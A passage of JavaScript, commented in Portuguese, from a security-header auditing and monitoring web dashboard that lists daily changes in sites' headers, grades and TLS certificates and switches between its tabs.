    if (ULT < 1) { $('#mudSub').textContent = 'Primeira leitura em ' + dataBr(D.historico[0].data); $('#mudancas').innerHTML = '<p class="mut">As mudanças aparecem a partir da segunda leitura diária: cabeçalhos que entraram ou saíram, troca de nota e certificados renovados.</p>'; }
    else {
      $('#mudSub').textContent = 'De ' + dataBr(D.historico[ULT - 1].data) + ' para ' + dataBr(D.historico[ULT].data);
      var itens = D.sites.map(function (s) {
        var a = perfil(s.id, ULT - 1), b = perfil(s.id, ULT); if (!a || !b || a === b) return '';
        var ka = (a.h || []).map(function (x) { return x[0]; }), kb = (b.h || []).map(function (x) { return x[0]; });
        var mais = kb.filter(function (k, i, l) { return ka.indexOf(k) < 0 && l.indexOf(k) === i; }), menos = ka.filter(function (k, i, l) { return kb.indexOf(k) < 0 && l.indexOf(k) === i; });
        var ra = AV[s.id][ULT - 1], rb = AV[s.id][ULT], t = [];
        if (mais.length) t.push('<span class="mais">+ ' + mais.map(PT.nome).join(', ') + '</span>');
        if (menos.length) t.push('<span class="menos">− ' + menos.map(PT.nome).join(', ') + '</span>');
        if (ra && rb && ra.grade !== rb.grade) t.push('nota ' + ra.grade + ' → <b style="color:' + PT.COR[rb.grade] + '">' + rb.grade + '</b>');
        if (a.tls && b.tls && a.tls.vence && b.tls.vence && a.tls.vence !== b.tls.vence) t.push('🔁 certificado renovado (vence ' + dataBr(b.tls.vence) + ')');
        if (!!a.erro !== !!b.erro) t.push(b.erro ? 'deixou de responder' : 'voltou a responder');
        if (!t.length) t.push('valores de cabeçalho ajustados');
        cont++;
        return '<div class="mud"><b>' + esc(s.nome) + '</b><br>' + t.join(' · ') + '</div>';
      }).join('');
      $('#mudancas').innerHTML = itens || '<p class="mut">Nada mudou desde a leitura anterior.</p>';
    }
    var venc = D.sites.filter(function (s) { var r = AV[s.id][ULT]; return r && r.dias != null && r.dias < 30; }).length;
    $('#contMon').textContent = cont + venc; $('#contMon').hidden = !(cont + venc);
    $('#contMon').title = cont + ' site(s) mudaram · ' + venc + ' certificado(s) vencem em menos de 30 dias';
  }

  /* =================== abas =================== */
  function abrirAba(aba, inicio) {
    if (!document.getElementById(aba) || !$('[data-aba="' + aba + '"]')) aba = 'auditor';
    $$('#abas button').forEach(function (b) { b.classList.toggle('ativa', b.getAttribute('data-aba') === aba); });
    $$('.aba').forEach(function (s) { s.hidden = s.id !== aba; });
    if (!inicio) history.replaceState(null, '', '#' + aba);
    if (aba === 'monitor') renderMonitor(false);
    if (aba === 'lab' && !LAB) abrirLab('xss');
    if (aba !== 'lab') limparTimers();
  }
  $('#abas').addEventListener('click', function (e) { var b = e.target.closest('[data-aba]'); if (b) abrirAba(b.getAttribute('data-aba')); });

  montarFontes(); renderGerador(); sugestao();
  var aba0 = (location.hash || '#auditor').slice(1);
  abrirAba(aba0, true);
  carregar().then(function () {
    montarFontes(); renderMud();
    if (!A) { auditarSite('portfolio'); var b = $('#fonteSites [data-site="portfolio"]'); if (b) b.classList.add('sel'); if (aba0 !== 'auditor') $('#resAud').hidden = false; }
    if (!$('#monitor').hidden) renderMonitor(false);
  }).catch(function () { $('#fonteSites').innerHTML = '<span class="mut">Não foi possível carregar o monitor.</span>'; $('#fonteDados').textContent = 'Não foi possível carregar os dados do monitor.'; });
  window.PT_ = { get D() { return D; }, AV: AV, get A() { return A; }, get R() { return R; }, G: G, referer: referer, abrirLab: abrirLab };
})();
